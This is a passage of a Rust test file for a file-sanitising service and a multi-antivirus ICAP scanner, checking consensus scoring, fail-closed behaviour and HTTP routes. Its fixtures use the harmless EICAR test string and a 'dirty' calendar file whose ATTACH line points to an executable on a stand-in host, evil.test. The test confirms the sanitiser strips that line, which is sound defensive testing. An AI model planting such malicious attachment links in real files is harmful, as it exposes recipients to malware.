    assert_eq!(rep_zst.engine, "zstd-cdr");
    assert_pass2_idempotent(&out_zst.unwrap(), "pkg.tar.zst", &policy);

    // 5. Single-file `.gz` (`brief.html.gz`) and `.zst` (`data.json.zst`)
    let gz_html = {
        let mut enc = GzEncoder::new(Vec::new(), GzCompression::default());
        enc.write_all(dirty_html).unwrap();
        enc.finish().unwrap()
    };
    let (rep_gz, out_gz) = protect_bytes(&gz_html, "archive/gzip", "brief.html.gz", &policy);
    assert_eq!(rep_gz.outcome, CdrOutcome::Sanitised);
    assert_eq!(rep_gz.engine, "gzip-cdr");
    assert_pass2_idempotent(&out_gz.unwrap(), "brief.html.gz", &policy);

    let zst_json =
        zstd::stream::encode_all(Cursor::new(b"{  \"b\": 2,   \"a\": 1 }\n".as_slice()), 3)
            .unwrap();
    let (rep_zj, out_zj) = protect_bytes(&zst_json, "archive/zstd", "data.json.zst", &policy);
    assert_eq!(rep_zj.outcome, CdrOutcome::Sanitised);
    assert_pass2_idempotent(&out_zj.unwrap(), "data.json.zst", &policy);
}

#[tokio::test]
async fn wave1_outbound_icap_multi_av_and_http_routes_e2e() {
    let eicar = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";

    // Spawn 2 independent mock commercial ICAP AV servers (Sophos + ESET)
    let (sophos_uri, h1) = spawn_mock_icap_av(
        "Sophos SAVDI 2.6",
        "SOPHOS-2026-12-20",
        b"EICAR-STANDARD",
        "sophos",
        "EICAR-AV-Test",
    )
    .await;
    let (eset_uri, h2) = spawn_mock_icap_av(
        "ESET ICAP Gateway 11",
        "ESET-2026-12-20",
        b"EICAR-STANDARD",
        "eset",
        "Eicar-Test-Signature",
    )
    .await;

    let endpoints_cfg = format!("sophos={sophos_uri},eset={eset_uri}");
    let svc = IcapMultiAvService::new();

    // 1. Clean file across both engines -> 0 score
    let clean_req = make_service_request(
        "clean.txt",
        b"Harmless briefing document".to_vec(),
        &endpoints_cfg,
        true,
        2,
    );
    let clean_out = svc.execute(&clean_req).await.unwrap();
    let clean_score: i32 = clean_out
        .sections
        .iter()
        .filter_map(|s| s.heuristic.as_ref().map(|h| h.score))
        .sum();
    assert_eq!(clean_score, 0, "clean file must score 0");

    // 2. EICAR with min_consensus=2 -> BOTH engines detect in parallel -> score 1000
    let eicar_req = make_service_request("eicar.com", eicar.to_vec(), &endpoints_cfg, true, 2);
    let eicar_out = svc.execute(&eicar_req).await.unwrap();
    let eicar_score: i32 = eicar_out
        .sections
        .iter()
        .filter_map(|s| s.heuristic.as_ref().map(|h| h.score))
        .sum();
    assert_eq!(eicar_score, 1000, "2-of-2 consensus hit must score 1000");
    assert!(eicar_out
        .sections
        .iter()
        .any(|s| s.title_text.contains("sophos:EICAR-AV-Test")
            && s.title_text.contains("eset:Eicar-Test-Signature")));

    // 3. Single-engine hit below min_consensus=2 -> sub-quorum suspicious score 500
    let (clean_only_uri, h3) = spawn_mock_icap_av(
        "Mock Clean Engine",
        "CLEAN-1",
        b"NEVER_MATCH_THIS_99999",
        "eset",
        "None",
    )
    .await;
    let mixed_cfg = format!("sophos={sophos_uri},cleanonly={clean_only_uri}");
    let subq_req = make_service_request("eicar.com", eicar.to_vec(), &mixed_cfg, true, 2);
    let subq_out = svc.execute(&subq_req).await.unwrap();
    let subq_score: i32 = subq_out
        .sections
        .iter()
        .filter_map(|s| s.heuristic.as_ref().map(|h| h.score))
        .sum();
    assert_eq!(subq_score, 500, "1-of-2 sub-quorum hit must score 500");

    // 4. Downed ICAP engine with fail_closed=true -> score 1000
    let dead_cfg = "dead=icap://127.0.0.1:1/avscan";
    let dead_req = make_service_request("brief.pdf", b"%PDF-1.7".to_vec(), dead_cfg, true, 1);
    let dead_out = svc.execute(&dead_req).await.unwrap();
    let dead_score: i32 = dead_out
        .sections
        .iter()
        .filter_map(|s| s.heuristic.as_ref().map(|h| h.score))
        .sum();
    assert_eq!(dead_score, 1000, "fail_closed outage must score 1000");

    // One appliance answering does not make up for another that is down.
    let partial_cfg = format!("sophos={sophos_uri},{dead_cfg}");
    let partial = make_service_request("a.txt", b"Briefing".to_vec(), &partial_cfg, false, 1);
    let partial_out = svc.execute(&partial).await.unwrap();
    let note = &partial_out.temp_data_updates[gantry_services::SCAN_UNAVAILABLE_KEY];
    assert_eq!(note, "no verdict from dead");

    // 5. Direct health probe (`OPTIONS`) verifies both engines + ISTags
    let health = check_icap_av_health(Some(&endpoints_cfg), true, 2).await;
    assert!(health.configured);
    assert_eq!(health.total_engines, 2);
    assert_eq!(health.reachable_engines, 2);
    assert_eq!(health.unreachable_engines, 0);
    assert!(health
        .engines
        .iter()
        .any(|e| e.name == "sophos" && e.istag.as_deref() == Some("SOPHOS-2026-12-20")));
    assert!(health
        .engines
        .iter()
        .any(|e| e.name == "eset" && e.istag.as_deref() == Some("ESET-2026-12-20")));

    // 6. Live HTTP test: `GET /api/v4/av/health` + `POST /api/v4/cdr/protect` on `.ics`
    let dir = tempdir().unwrap();
    let markings = ClassificationEngine::new(au_pspf_ism_config()).unwrap();
    let storage = Storage::open(dir.path(), markings).unwrap();
    let engine = GantryEngine::new(storage, EngineConfig::default());
    let state = AppState::new(engine, true, None, 100).with_runtime_flags(false, false);
    let app = build_router(state);

    std::env::set_var("GANTRY_ICAP_AV_ENDPOINTS", &endpoints_cfg);
    std::env::set_var("GANTRY_ICAP_AV_FAIL_CLOSED", "true");
    std::env::set_var("GANTRY_ICAP_AV_MIN_CONSENSUS", "2");

    let av_resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method("GET")
                .uri("/api/v4/av/health")
                .body(axum::body::Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(av_resp.status(), StatusCode::OK);
    let av_bytes = axum::body::to_bytes(av_resp.into_body(), 1024 * 1024)
        .await
        .unwrap();
    let av_json: Value = serde_json::from_slice(&av_bytes).unwrap();
    assert_eq!(av_json["api_response"]["status"], "ok");
    assert_eq!(
        av_json["api_response"]["icap_multi_av"]["reachable_engines"],
        2
    );

    // Now test `POST /api/v4/cdr/protect` with an `.ics` file over HTTP
    let dirty_ics = b"BEGIN:VCALENDAR\r\nVERSION:2.0\r\nBEGIN:VEVENT\r\nSUMMARY:Ops Sync\r\nATTACH:https://evil.test/a.exe\r\nEND:VEVENT\r\nEND:VCALENDAR\r\n";
    let cdr_resp = app
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/v4/cdr/protect?name=sync.ics&format=json")
                .header(header::CONTENT_TYPE, "application/octet-stream")
                .body(axum::body::Body::from(dirty_ics.as_slice()))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(cdr_resp.status(), StatusCode::OK);
    let cdr_bytes = axum::body::to_bytes(cdr_resp.into_body(), 1024 * 1024)
        .await
        .unwrap();
    let cdr_json: Value = serde_json::from_slice(&cdr_bytes).unwrap();
    assert_eq!(cdr_json["api_response"]["report"]["outcome"], "sanitised");
    assert_eq!(cdr_json["api_response"]["report"]["engine"], "ics-cdr");
    let rebuilt_b64 = cdr_json["api_response"]["sanitized_base64"]
        .as_str()
        .unwrap();
    let rebuilt = String::from_utf8(STANDARD.decode(rebuilt_b64).unwrap()).unwrap();
    assert!(rebuilt.contains("SUMMARY:Ops Sync") && !rebuilt.contains("ATTACH"));

    std::env::remove_var("GANTRY_ICAP_AV_ENDPOINTS");
    std::env::remove_var("GANTRY_ICAP_AV_FAIL_CLOSED");
    std::env::remove_var("GANTRY_ICAP_AV_MIN_CONSENSUS");

    h1.abort();
    h2.abort();
    h3.abort();
}
